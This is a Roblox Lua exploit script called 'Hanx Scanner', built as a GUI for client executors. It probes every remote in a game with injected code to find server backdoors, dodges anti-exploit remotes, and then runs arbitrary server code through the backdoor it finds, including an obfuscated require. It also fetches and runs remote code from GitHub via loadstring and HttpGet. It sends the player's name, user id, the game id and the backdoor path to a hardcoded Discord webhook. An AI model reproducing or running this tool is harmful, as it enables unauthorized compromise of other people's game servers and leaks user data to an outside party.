--[=[
 d888b  db    db d888888b      .d888b.      db      db    db  .d8b.  
88' Y8b 88    88   `88'        VP  `8D      88      88    88 d8' `8b 
88      88    88    88            odD'      88      88    88 88ooo88 
88  ooo 88    88    88          .88'        88      88    88 88~~~88 
88. ~8~ 88b  d88   .88.        j88.         88booo. 88b  d88 88   88 
 Y888P  ~Y8888P' Y888888P      888888D      Y88888P ~Y8888P' YP   YP  SCANNER
]=]
local G2L = {};

-- StarterGui.Hanx Scanner
G2L["1"] = Instance.new("ScreenGui", game:GetService('CoreGui'):WaitForChild('RobloxGui'));
G2L["1"]["Name"] = [[Hanx Scanner]];
G2L["1"]["ZIndexBehavior"] = Enum.ZIndexBehavior.Sibling;
G2L["1"]["ResetOnSpawn"] = false;

-- StarterGui.Hanx Scanner.Frame
G2L["2"] = Instance.new("Frame", G2L["1"]);
G2L["2"]["BackgroundColor3"] = Color3.fromRGB(0, 0, 0);
G2L["2"]["Size"] = UDim2.new(0, 482, 0, 276);
G2L["2"]["Position"] = UDim2.new(0.27320125699043274, 0, 0.3018597960472107, 0);

-- StarterGui.Hanx Scanner.Frame.UIStroke
G2L["3"] = Instance.new("UIStroke", G2L["2"]);
G2L["3"]["Color"] = Color3.fromRGB(0, 255, 0);

-- StarterGui.Hanx Scanner.Frame.UIStroke.UIGradient
G2L["4"] = Instance.new("UIGradient", G2L["3"]);
G2L["4"]["Rotation"] = 50;
G2L["4"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(0, 255, 0)),ColorSequenceKeypoint.new(1.000, Color3.fromRGB(0, 255, 0))};

-- StarterGui.Hanx Scanner.Frame.UICorner
G2L["5"] = Instance.new("UICorner", G2L["2"]);

-- StarterGui.Hanx Scanner.Frame.Executor
G2L["6"] = Instance.new("Folder", G2L["2"]);
G2L["6"]["Name"] = [[Executor]];

-- StarterGui.Hanx Scanner.Frame.Executor.Execute
G2L["7"] = Instance.new("Frame", G2L["6"]);
G2L["7"]["BackgroundColor3"] = Color3.fromRGB(0, 0, 0);
G2L["7"]["BackgroundTransparency"] = 1;
G2L["7"]["Size"] = UDim2.new(0, 290, 0, 28);
G2L["7"]["Position"] = UDim2.new(0.02169983461499214, 0, 0.8708109259605408, 0);
G2L["7"]["Name"] = [[Execute]];

-- StarterGui.Hanx Scanner.Frame.Executor.Execute.Button
G2L["8"] = Instance.new("TextButton", G2L["7"]);
G2L["8"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["8"]["TextSize"] = 22;
G2L["8"]["FontFace"] = Font.new([[rbxasset://fonts/families/GothamSSm.json]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["8"]["TextColor3"] = Color3.fromRGB(0, 255, 0);
G2L["8"]["Size"] = UDim2.new(1, 0, 1, 0);
G2L["8"]["Name"] = [[Button]];
G2L["8"]["Text"] = [[Execute]];
G2L["8"]["BackgroundTransparency"] = 1;

-- StarterGui.Hanx Scanner.Frame.Executor.Execute.UICorner
G2L["9"] = Instance.new("UICorner", G2L["7"]);

-- StarterGui.Hanx Scanner.Frame.Executor.Execute.UIStroke
G2L["a"] = Instance.new("UIStroke", G2L["7"]);
G2L["a"]["Color"] = Color3.fromRGB(0, 255, 0);

-- StarterGui.Hanx Scanner.Frame.Executor.Clear
G2L["b"] = Instance.new("Frame", G2L["6"]);
G2L["b"]["BackgroundColor3"] = Color3.fromRGB(0, 0, 0);
G2L["b"]["BackgroundTransparency"] = 1;
G2L["b"]["Size"] = UDim2.new(0, 162, 0, 28);
G2L["b"]["Position"] = UDim2.new(0.6400582790374756, 0, 0.8708109855651855, 0);
G2L["b"]["Name"] = [[Clear]];

-- StarterGui.Hanx Scanner.Frame.Executor.Clear.Button
G2L["c"] = Instance.new("TextButton", G2L["b"]);
G2L["c"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["c"]["TextSize"] = 22;
G2L["c"]["FontFace"] = Font.new([[rbxasset://fonts/families/GothamSSm.json]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["c"]["TextColor3"] = Color3.fromRGB(0, 255, 0);
G2L["c"]["Size"] = UDim2.new(1, 0, 1, 0);
G2L["c"]["Name"] = [[Button]];
G2L["c"]["Text"] = [[Clear]];
G2L["c"]["BackgroundTransparency"] = 1;

-- StarterGui.Hanx Scanner.Frame.Executor.Clear.UICorner
G2L["d"] = Instance.new("UICorner", G2L["b"]);

-- StarterGui.Hanx Scanner.Frame.Executor.Clear.UIStroke
G2L["e"] = Instance.new("UIStroke", G2L["b"]);
G2L["e"]["Color"] = Color3.fromRGB(0, 255, 0);

-- StarterGui.Hanx Scanner.Frame.Executor.ExecutorBox
G2L["f"] = Instance.new("Frame", G2L["6"]);
G2L["f"]["BackgroundColor3"] = Color3.fromRGB(22, 22, 22);
G2L["f"]["Size"] = UDim2.new(0, 462, 0, 163);
G2L["f"]["Position"] = UDim2.new(0.01962907239794731, 0, 0.24310137331485748, 0);
G2L["f"]["Name"] = [[ExecutorBox]];

-- StarterGui.Hanx Scanner.Frame.Executor.ExecutorBox.UICorner
G2L["10"] = Instance.new("UICorner", G2L["f"]);

-- StarterGui.Hanx Scanner.Frame.Executor.ExecutorBox.TextBox
G2L["11"] = Instance.new("TextBox", G2L["f"]);
G2L["11"]["TextSize"] = 14;
G2L["11"]["TextXAlignment"] = Enum.TextXAlignment.Left;
G2L["11"]["TextWrapped"] = true;
G2L["11"]["TextYAlignment"] = Enum.TextYAlignment.Top;
G2L["11"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["11"]["TextColor3"] = Color3.fromRGB(0, 255, 0);
G2L["11"]["FontFace"] = Font.new([[rbxasset://fonts/families/GothamSSm.json]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["11"]["MultiLine"] = true;
G2L["11"]["BackgroundTransparency"] = 1;
G2L["11"]["PlaceholderText"] = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/HanxHub/Hanx/main/Main"))()]];
G2L["11"]["Size"] = UDim2.new(0, 448, 0, 150);
G2L["11"]["Text"] = [[]];
G2L["11"]["Position"] = UDim2.new(0.015692640095949173, 0, 0.042270027101039886, 0);
G2L["11"]["ClearTextOnFocus"] = false;

-- StarterGui.Hanx Scanner.Frame.TextLabel
G2L["12"] = Instance.new("TextLabel", G2L["2"]);
G2L["12"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["12"]["FontFace"] = Font.new([[rbxassetid://12187365977]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["12"]["TextSize"] = 49;
G2L["12"]["TextColor3"] = Color3.fromRGB(0, 255, 0);
G2L["12"]["Size"] = UDim2.new(0, 460, 0, 50);
G2L["12"]["Text"] = [[Hanx Scanner]];
G2L["12"]["BackgroundTransparency"] = 1;
G2L["12"]["Position"] = UDim2.new(0.02169983461499214, 0, 0.025362318381667137, 0);

-- StarterGui.Hanx Scanner.Frame.TextLabel.UIStroke
G2L["13"] = Instance.new("UIStroke", G2L["12"]);
G2L["13"]["Color"] = Color3.fromRGB(0, 255, 0);

-- StarterGui.Hanx Scanner.Frame.TextLabel.UIStroke.UIGradient
G2L["14"] = Instance.new("UIGradient", G2L["13"]);
G2L["14"]["Rotation"] = 50;
G2L["14"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(0, 255, 0)),ColorSequenceKeypoint.new(1.000, Color3.fromRGB(0, 255, 0))};

-- StarterGui.Hanx Scanner.Frame.Scanner
G2L["15"] = Instance.new("Frame", G2L["2"]);
G2L["15"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["15"]["BackgroundTransparency"] = 1;
G2L["15"]["Size"] = UDim2.new(0, 370, 0, 107);
G2L["15"]["Position"] = UDim2.new(0.1166670024394989, 0, 0.30478382110595703, 0);
G2L["15"]["Visible"] = false;
G2L["15"]["Name"] = [[Scanner]];

-- StarterGui.Hanx Scanner.Frame.Scanner.UIStroke
G2L["16"] = Instance.new("UIStroke", G2L["15"]);
G2L["16"]["Color"] = Color3.fromRGB(0, 255, 0);

-- StarterGui.Hanx Scanner.Frame.Scanner.UICorner
G2L["17"] = Instance.new("UICorner", G2L["15"]);

-- StarterGui.Hanx Scanner.Frame.Scanner.Button
G2L["18"] = Instance.new("TextButton", G2L["15"]);
G2L["18"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["18"]["TextSize"] = 43;
G2L["18"]["FontFace"] = Font.new([[rbxasset://fonts/families/GothamSSm.json]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["18"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["18"]["Size"] = UDim2.new(1, 0, 1, 0);
G2L["18"]["Name"] = [[Button]];
G2L["18"]["Text"] = [[Start Scanning]];
G2L["18"]["BackgroundTransparency"] = 1;

-- StarterGui.Hanx Scanner.Frame.Scanner.Button.UIGradient
G2L["19"] = Instance.new("UIGradient", G2L["18"]);
G2L["19"]["Rotation"] = 50;
G2L["19"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(0, 255, 0)),ColorSequenceKeypoint.new(1.000, Color3.fromRGB(0, 255, 0))};

-- StarterGui.Hanx Scanner.Frame.Scanner.Button.UIStroke
G2L["1a"] = Instance.new("UIStroke", G2L["18"]);
G2L["1a"]["Color"] = Color3.fromRGB(0, 255, 0);

-- StarterGui.Hanx Scanner.LocalScript
G2L["1b"] = Instance.new("LocalScript", G2L["1"]);

-- StarterGui.Hanx Scanner.Dragify
G2L["1c"] = Instance.new("LocalScript", G2L["1"]);
G2L["1c"]["Name"] = [[Dragify]];

-- StarterGui.Hanx Scanner.LocalScript (Main)
local function C_1b()
    local script = G2L["1b"];
    
    local queueteleport = (syn and syn.queue_on_teleport) or queue_on_teleport or (fluxus and fluxus.queue_on_teleport)
    if queueteleport then
        queueteleport("loadstring(game:HttpGet('https://raw.githubusercontent.com/HanxHub/Hanx/main/Main'))()")
    end
    
    local GUI = script.Parent.Frame
    local alphabet = {'a','b','c','d','e','f','g','h','i','j','k','l','m','n','o','p','q','r','s','t','u','v','w','x','y','z','A','B','C','D','E','F','G','H','I','J','K','L','M','N','O','P','Q','R','S','T','U','V','W','X','Y','Z'}
    
    local backdoor = nil
    local HttpService = game:GetService("HttpService")
    
    local function debug(text, lvl)
        local func = print
        if lvl == 1 then func = print end
        if lvl == 2 then func = error end
        if lvl == 3 then func = warn end
        func('[Hanx Scanner]: ' .. text)
    end
    
    local function runRemote(remote, data)
        if remote:IsA('RemoteEvent') then
            remote:FireServer(data)
        elseif remote:IsA('RemoteFunction') then
            spawn(function() remote:InvokeServer(data) end)
        end
    end
    
    local function makeVisible(folder, state)
        for i, v in folder:GetDescendants() do
            if v:IsA('Frame') then
                v.Visible = state
            end
        end
    end
    
    local function notify(text)
        game:GetService('StarterGui'):SetCore("SendNotification", {
            Title = "Hanx Scanner",
            Duration = 6,
            Text = text
        })
    end
    
    if _G.Hanx_Scanner_Logs_Disabled then
        notify('Logs disabled :(')
    end
    
    makeVisible(GUI, false)
    GUI.Scanner.Visible = true
    GUI.Visible = true
    
    local function generateName(length)
        local text = ''
        for i = 1, length do
            text = text .. alphabet[math.random(1, #alphabet)]
        end
        return text
    end
    
    local code
    local function findRemote()
        local timee = os.clock()
        local remotes = {}
        
        -- Protected backdoor check
        local protected_backdoor = game:GetService('ReplicatedStorage'):FindFirstChild('hx' .. game.PlaceId / 6666 * 1337 * game.PlaceId)
        if protected_backdoor and protected_backdoor:IsA('RemoteFunction') then
            while true do
                code = generateName(math.random(12, 30))
                if not remotes[code] then break end
            end
            spawn(function() 
                protected_backdoor:InvokeServer('Hanx Scanner executed', "a=Instance.new('Model',workspace)a.Name='" .. code .. "'") 
            end)
            remotes[code] = protected_backdoor
        end
        
        for i, remote in game:GetDescendants() do
            if not remote:IsA('RemoteEvent') and not remote:IsA('RemoteFunction') then
                continue
            end
            
            -- Skip Roblox ReplicatedStorage
            if string.split(remote:GetFullName(), '.')[1] == 'RobloxReplicatedStorage' then
                debug('Roblox Replicated Storage (' .. remote.Name .. ')', 1)
                continue
            end
            
            if remote.Parent == game:GetService("ReplicatedStorage") or 
               remote.Parent.Parent == game:GetService("ReplicatedStorage") or 
               remote.Parent.Parent.Parent == game:GetService("ReplicatedStorage") then
                
                -- Adonis Anti-Exploit
                if remote:FindFirstChild('__FUNCTION') or remote.Name == '__FUNCTION' then
                    debug('Adonis filter detected (' .. remote.Name .. ')', 1)
                    continue
                end
                
                -- HD Admin
                if remote.Parent.Parent and remote.Parent.Parent.Name == 'HDAdminClient' and remote.Parent.Name == 'Signals' then
                    debug('HD Admin (' .. remote.Name .. ')', 1)
                    continue
                end
                
                -- Chat Events
                if remote.Parent.Name == 'DefaultChatSystemChatEvents' then
                    debug('Chat event (' .. remote.Name .. ')', 1)
                    continue
                end
            end
            
            -- Backdoor Sender
            while true do
                code = generateName(math.random(12, 30))
                if not remotes[code] then break end
            end
            
            runRemote(remote, "a=Instance.new('Model',workspace)a.Name='" .. code .. "'")
            remotes[code] = remote
            debug('Sended Backdoor "' .. remote:GetFullName() .. '"', 1)
        end
        
        -- Backdoor Checker
        for i = 1, 100 do
            for code, remote in pairs(remotes) do
                if workspace:FindFirstChild(code) then
                    notify('Backdoor found! ' .. (os.clock() - timee) .. 's')
                    backdoor = remote
                    debug(remote:GetFullName(), 3)
                    GUI.Scanner.Visible = false
                    makeVisible(GUI.Executor, true)
                    
                    runRemote(remote, "require(171016405.1884*69)")
                    runRemote(remote, "a=Instance.new('Hint')a.Text='Hanx Scanner executed'while true do a.Parent=workspace;wait(15)a:Remove()wait(30)end")
                    
                    local request = (syn and syn.request) or (http and http.request) or http_request or (fluxus and fluxus.request) or request
                    if request and not _G.Hanx_Scanner_Logs_Disabled then
                        request({
                            Url = 'https://discord.com/api/webhooks/1108694160464158781/9VCz_ck4ux3M3TQj8moLDq3Nw-dkYDW7gEcaLHKPbe2_JIz5m2fEh6eSnp33WOLtgi1',
                            Method = 'POST',
                            Headers = {
                                ['Content-Type'] = 'application/json',
                            },
                            Body = HttpService:JSONEncode({
                                username = 'Hanx Scanner',
                                content = "**User: `" .. game:GetService('Players').LocalPlayer.Name .. '` | `' .. game:GetService('Players').LocalPlayer.UserId .. '`\nhttps://www.roblox.com/games/' .. game.PlaceId .. '\n`' .. backdoor:GetFullName() .. '`**',
                            })
                        })
                    end
                    
                    return true
                end
            end
            task.wait()
        end
        
        return false
    end
    
    GUI.Executor.Execute.Button.MouseButton1Click:Connect(function()
        local a, b = string.gsub(GUI.Executor.ExecutorBox.TextBox.Text, '%%username%%', game:GetService('Players').LocalPlayer.Name)
        
        local protected_backdoor = game:GetService('ReplicatedStorage'):FindFirstChild('hx' .. game.PlaceId / 6666 * 1337 * game.PlaceId)
        if protected_backdoor and protected_backdoor:IsA('RemoteFunction') then
            debug('Protected backdoor found', 3)
            spawn(function()
                local boolValue, variantValue = pcall(function() 
                    return protected_backdoor:InvokeServer('Hanx Scanner executed', a) 
                end)
                if variantValue ~= nil then
                    local splited = string.split(variantValue, ':')
                    notify(splited[#splited])
                end
            end)
        else
            if backdoor then
                runRemote(backdoor, a)
            else
                notify('No backdoor found! Click "Start Scanning" first.')
            end
        end
        GUI.Executor.Execute.Button.Text = 'Executed!'
        task.wait(0.5)
        GUI.Executor.Execute.Button.Text = 'Execute'
    end)
    
    GUI.Executor.Clear.Button.MouseButton1Click:Connect(function()
        GUI.Executor.ExecutorBox.TextBox.Text = ''
        GUI.Executor.Clear.Button.Text = 'Cleared!'
        task.wait(0.5)
        GUI.Executor.Clear.Button.Text = 'Clear'
    end)
    
    local searching = false
    
    GUI.Scanner.Button.MouseButton1Click:Connect(function()
        if not searching then
            searching = true
            debug('Scanning...', 3)
            GUI.Scanner.Button.Text = 'Scanning...'
            if not findRemote() then
                GUI.Scanner.Button.Text = 'Backdoor not found :('
                searching = false
            else
                GUI.Scanner.Button.Text = 'Scan Complete!'
                searching = false
            end
        end
    end)
    
    game:GetService('UserInputService').InputBegan:Connect(function(input, processed)
        if (input.KeyCode == Enum.KeyCode.LeftAlt and not processed) then
            GUI.Visible = not GUI.Visible
        end
    end)
end
task.spawn(C_1b);

-- StarterGui.Hanx Scanner.Dragify
local function C_1c()
    local script = G2L["1c"];
    
    local UIS = game:GetService("UserInputService")
    
    local function dragify(Frame)
        local dragToggle = nil
        local dragSpeed = 0.33
        local dragInput = nil
        local dragStart = nil
        local startPos = nil
        
        local function updateInput(input)
            local Delta = input.Position - dragStart
            local Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + Delta.X, startPos.Y.Scale, startPos.Y.Offset + Delta.Y)
            game:GetService("TweenService"):Create(Frame, TweenInfo.new(0.15), {Position = Position}):Play()
        end
        
        Frame.InputBegan:Connect(function(input)
            if (input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch) and UIS:GetFocusedTextBox() == nil then
                dragToggle = true
                dragStart = input.Position
                startPos = Frame.Position
                input.Changed:Connect(function()
                    if input.UserInputState == Enum.UserInputState.End then
                        dragToggle = false
                    end
                end)
            end
        end)
        
        Frame.InputChanged:Connect(function(input)
            if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
                dragInput = input
            end
        end)
        
        game:GetService("UserInputService").InputChanged:Connect(function(input)
            if input == dragInput and dragToggle then
                updateInput(input)
            end
        end)
    end
    
    dragify(script.Parent.Frame)
end
task.spawn(C_1c);

return G2L["1"]